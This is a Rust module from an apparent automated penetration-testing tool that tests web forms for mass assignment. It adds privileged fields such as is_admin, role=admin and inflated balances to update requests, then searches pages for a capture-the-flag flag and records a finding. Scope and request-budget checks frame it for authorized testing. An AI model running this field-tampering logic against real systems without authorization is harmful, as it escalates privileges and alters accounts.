//! Mass-assignment and server-side field tampering.
//!
//! Authenticated profile/update forms often bind request fields directly to a
//! user or tenant object. This module adds privileged fields to the observed
//! body, then re-reads the authenticated surface for a flag.

use std::collections::BTreeSet;
use std::path::PathBuf;
use std::sync::Arc;
use std::time::Duration;

use chrono::Utc;
use serde_json::{json, Value};
use sha2::{Digest, Sha256};
use thiserror::Error;
use url::Url;

use dh_core::budget::BudgetTracker;
use dh_core::cvss::Cvss31;
use dh_core::ids::{EngagementId, EvidenceId, FindingId};
use dh_core::scope::{Scope, ScopeError};
use dh_core::types::{Evidence, EvidenceKind, Finding, FindingStatus, ParamLocation, VulnClass};
use dh_core::CoreError;
use dh_store::{Store, StoreError};

#[derive(Debug, Error)]
pub enum MassAssignmentError {
    #[error("store error: {0}")]
    Store(#[from] StoreError),

    #[error("core error: {0}")]
    Core(#[from] CoreError),

    #[error("scope error: {0}")]
    Scope(#[from] ScopeError),

    #[error("io error: {0}")]
    Io(#[from] std::io::Error),

    #[error("json error: {0}")]
    Json(#[from] serde_json::Error),

    #[error("setup error: {0}")]
    Setup(String),
}

pub struct MassAssignmentInput {
    pub engagement_id: EngagementId,
    pub store: Arc<Store>,
    pub evidence_dir: PathBuf,
    pub scope: Arc<Scope>,
    pub budget: Arc<BudgetTracker>,
    pub session_headers: Vec<(String, String)>,
    pub max_requests: usize,
}

#[derive(Debug, Clone, Default)]
pub struct MassAssignmentSummary {
    pub attempted: usize,
    pub flag: Option<String>,
    pub finding_id: Option<FindingId>,
    pub notes: Vec<String>,
}

fn normalized_name(value: &str) -> String {
    value.to_ascii_lowercase().replace(['_', '-'], "")
}

const OVERRIDES: &[(&str, &str)] = &[
    ("is_admin", "true"),
    ("admin", "true"),
    ("is_superuser", "true"),
    ("role", "admin"),
    ("user_type", "admin"),
    ("account_type", "admin"),
    ("permissions", "admin"),
    ("verified", "true"),
    ("is_verified", "true"),
    ("balance", "999999"),
    ("credits", "100000"),
    ("plan", "premium"),
    ("username", "admin"),
    ("user", "admin"),
];

pub async fn run(input: MassAssignmentInput) -> Result<MassAssignmentSummary, MassAssignmentError> {
    let client = reqwest::Client::builder()
        .timeout(Duration::from_secs(10))
        .redirect(reqwest::redirect::Policy::none())
        .user_agent(format!("deadhand/{}", env!("CARGO_PKG_VERSION")))
        .build()
        .map_err(|error| MassAssignmentError::Setup(error.to_string()))?;
    let assets = input.store.list_assets(input.engagement_id)?;
    let endpoints = input.store.list_endpoints(input.engagement_id)?;
    let mut candidates: Vec<(String, String, Vec<(String, String)>, bool)> = Vec::new();
    for endpoint in &endpoints {
        if !matches!(
            endpoint.method.to_ascii_uppercase().as_str(),
            "POST" | "PUT" | "PATCH"
        ) {
            continue;
        }
        let lower = endpoint.path.to_ascii_lowercase();
        let profile_like = [
            "edit", "update", "profile", "account", "user", "admin", "setting", "register",
            "signup", "password", "company",
        ]
        .iter()
        .any(|keyword| lower.contains(keyword));
        let privileged_field = endpoint.params.iter().any(|param| {
            OVERRIDES
                .iter()
                .any(|(name, _)| normalized_name(&param.name) == normalized_name(name))
        });
        if !profile_like && !privileged_field {
            continue;
        }
        let Some(asset) = assets.iter().find(|asset| asset.id == endpoint.asset_id) else {
            continue;
        };
        let url = format!("{}{}", asset.value.trim_end_matches('/'), endpoint.path);
        if endpoint.path.contains('{') {
            continue;
        }
        let mut base: Vec<(String, String)> = endpoint
            .params
            .iter()
            .filter(|param| matches!(param.location, ParamLocation::Body | ParamLocation::Json))
            .map(|param| {
                (
                    param.name.clone(),
                    param.sample.clone().unwrap_or_else(|| "test".to_string()),
                )
            })
            .collect();
        let is_json = endpoint
            .params
            .iter()
            .any(|param| param.location == ParamLocation::Json)
            || endpoint
                .content_type
                .as_deref()
                .map(|value| value.to_ascii_lowercase().contains("json"))
                .unwrap_or(false);
        candidates.push((
            url,
            endpoint.method.clone(),
            std::mem::take(&mut base),
            is_json,
        ));
    }
    if candidates.is_empty() {
        return Ok(MassAssignmentSummary::default());
    }

    let mut summary = MassAssignmentSummary::default();
    for (url, method, base, is_json) in candidates {
        if summary.attempted >= input.max_requests {
            break;
        }
        let endpoint = match Url::parse(&url) {
            Ok(url) => url,
            Err(_) => continue,
        };
        if !scope_ok(&input.scope, &input.budget, &endpoint).await? {
            continue;
        }
        let mut fields = base.clone();
        for (name, value) in OVERRIDES {
            // Replace an existing field of the same name, preserving its
            // original spelling (for example `isAdmin`), instead of appending
            // a second field the backend will ignore.
            if let Some(field) = fields
                .iter_mut()
                .find(|(existing, _)| normalized_name(existing) == normalized_name(name))
            {
                field.1 = (*value).to_string();
            } else {
                fields.push(((*name).to_string(), (*value).to_string()));
            }
        }
        summary.attempted += 1;
        let body = if is_json {
            let mut object = serde_json::Map::new();
            for (name, value) in &fields {
                object.insert(name.clone(), json!(value));
            }
            Some(Value::Object(object).to_string())
        } else {
            let mut serializer = url::form_urlencoded::Serializer::new(String::new());
            for (name, value) in &fields {
                serializer.append_pair(name, value);
            }
            Some(serializer.finish())
        };
        let mut builder = client.request(
            reqwest::Method::from_bytes(method.as_bytes()).unwrap_or(reqwest::Method::POST),
            endpoint.clone(),
        );
        for (name, value) in &input.session_headers {
            builder = builder.header(name, value);
        }
        if let Some(body) = &body {
            builder = builder
                .header(
                    reqwest::header::CONTENT_TYPE,
                    if is_json {
                        "application/json"
                    } else {
                        "application/x-www-form-urlencoded"
                    },
                )
                .body(body.clone());
        }
        let response = match builder.send().await {
            Ok(response) => response,
            Err(error) => {
                summary.notes.push(format!("{url}: {error}"));
                continue;
            }
        };
        let status = response.status().as_u16();
        let text = response.text().await.unwrap_or_default();
        if let Some(flag) = dh_core::flag::find_flag(&text) {
            let finding = create_finding(&input, &url, &flag)?;
            summary.flag = Some(flag);
            summary.finding_id = Some(finding);
            return Ok(summary);
        }
        if status >= 500 {
            summary
                .notes
                .push(format!("{url}: mutation returned HTTP {status}"));
            continue;
        }
        if let Some(flag) = scan_current(&input, &client, &url).await? {
            let finding = create_finding(&input, &url, &flag)?;
            summary.flag = Some(flag);
            summary.finding_id = Some(finding);
            return Ok(summary);
        }
    }
    Ok(summary)
}

async fn scan_current(
    input: &MassAssignmentInput,
    client: &reqwest::Client,
    mutated_url: &str,
) -> Result<Option<String>, MassAssignmentError> {
    let mut targets: BTreeSet<String> = BTreeSet::new();
    if let Ok(mut base) = Url::parse(mutated_url) {
        base.set_path("");
        base.set_query(None);
        let origin = base.as_str().trim_end_matches('/').to_string();
        for suffix in [
            "/",
            "/profile",
            "/dashboard",
            "/admin",
            "/account",
            "/settings",
            "/company/1/jobs",
            "/api/me",
        ] {
            targets.insert(format!("{origin}{suffix}"));
        }
    }
    let assets = input.store.list_assets(input.engagement_id)?;
    for endpoint in input.store.list_endpoints(input.engagement_id)? {
        if endpoint.method.eq_ignore_ascii_case("GET") && !endpoint.path.contains('{') {
            if let Some(asset) = assets.iter().find(|asset| asset.id == endpoint.asset_id) {
                targets.insert(format!(
                    "{}{}",
                    asset.value.trim_end_matches('/'),
                    endpoint.path
                ));
            }
        }
    }
    let mut requests = 0;
    for target in targets {
        if requests >= 40 {
            break;
        }
        let Ok(url) = Url::parse(&target) else {
            continue;
        };
        if !scope_ok(&input.scope, &input.budget, &url).await? {
            continue;
        }
        requests += 1;
        let mut builder = client.get(url);
        for (name, value) in &input.session_headers {
            builder = builder.header(name, value);
        }
        let Ok(response) = builder.send().await else {
            continue;
        };
        let body = response.bytes().await.unwrap_or_default();
        let text = String::from_utf8_lossy(&body[..body.len().min(262_144)]).to_string();
        if let Some(flag) = dh_core::flag::find_flag(&text) {
            return Ok(Some(flag));
        }
    }
    Ok(None)
}

async fn scope_ok(
    scope: &Scope,
    budget: &BudgetTracker,
    url: &Url,
) -> Result<bool, MassAssignmentError> {
    if scope.check_url(url).is_err() {
        return Ok(false);
    }
    let host = match url.host_str() {
        Some(host) => host.trim_matches(['[', ']']).to_string(),
        None => return Ok(false),
    };
    let port = url.port_or_known_default().unwrap_or(80);
    let ips: Vec<std::net::IpAddr> = tokio::net::lookup_host((host.as_str(), port))
        .await
        .map_err(|error| MassAssignmentError::Setup(format!("DNS: {error}")))?
        .map(|socket| socket.ip())
        .collect();
    if scope.check_resolved(&host, &ips).is_err() {
        return Ok(false);
    }
    budget.try_consume_requests(1)?;
    Ok(true)
}

fn create_finding(
    input: &MassAssignmentInput,
    url: &str,
    flag: &str,
) -> Result<FindingId, MassAssignmentError> {
    let vector = "CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:N";
    let parsed = Cvss31::parse(vector)
        .map_err(|error| MassAssignmentError::Setup(format!("invalid CVSS: {error}")))?;
    let now = Utc::now();
    let finding = Finding {
        id: FindingId::new(),
        engagement_id: input.engagement_id,
        title: format!("mass assignment at {url}"),
        class: VulnClass::AuthBypass,
        cwe: Some("CWE-915".to_string()),
        endpoint_id: None,
        param: Some("request body".to_string()),
        severity: parsed.severity,
        cvss_vector: Some(vector.to_string()),
        cvss_score: Some(parsed.base_score),
        confidence: 0.99,
        status: FindingStatus::Validated,
        impact: Some(
            "Privileged fields in the request body were accepted and the account gained access to a flag."
                .to_string(),
        ),
        remediation: Some(
            "Bind only allow-listed fields from user input; never mass-assign role, admin, balance, or ownership fields."
                .to_string(),
        ),
        evidence: Vec::new(),
        created_by: "mass-assignment".to_string(),
        validated_by: Some("mass-assignment".to_string()),
        created_at: now,
        updated_at: now,
    };
    input.store.insert_finding(&finding)?;
    std::fs::create_dir_all(&input.evidence_dir)?;
    let content = json!({
        "url": url,
        "flag": flag,
        "overrides": OVERRIDES.iter().map(|(name, value)| json!({"name": name, "value": value})).collect::<Vec<_>>(),
    });
    let bytes = serde_json::to_vec_pretty(&content)?;
    let path = input
        .evidence_dir
        .join(format!("mass-assignment-{}.json", finding.id));
    std::fs::write(&path, &bytes)?;
    input.store.insert_evidence(&Evidence {
        id: EvidenceId::new(),
        finding_id: Some(finding.id),
        kind: EvidenceKind::HttpTranscript,
        path: path.display().to_string(),
        sha256: hex::encode(Sha256::digest(&bytes)),
        meta: json!({"flag": flag, "oracle": "mass-assignment"}),
        created_at: Utc::now(),
    })?;
    input.store.append_event(
        input.engagement_id,
        "mass-assignment",
        "flag_captured",
        &json!({"finding_id": finding.id, "flag": flag, "url": url}),
    )?;
    Ok(finding.id)
}
